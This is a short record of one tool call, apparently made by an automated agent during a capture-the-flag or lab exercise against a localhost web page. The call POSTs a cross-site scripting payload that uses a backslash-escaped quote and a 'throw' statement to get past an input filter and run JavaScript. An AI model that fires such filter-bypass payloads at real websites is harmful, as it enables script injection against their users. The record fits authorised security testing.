# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 验证反斜杠转义双引号是否绕过过滤并触发JS执行","directly_call_identifier":"test_backslash_escape_xss","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"Sorry","method":"POST","post-params":"name=\\\";throw'XSS'//","redirect-times":3,"regexp-match":"(?i)(flag|throw|XSS)","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32786/page"}}
```

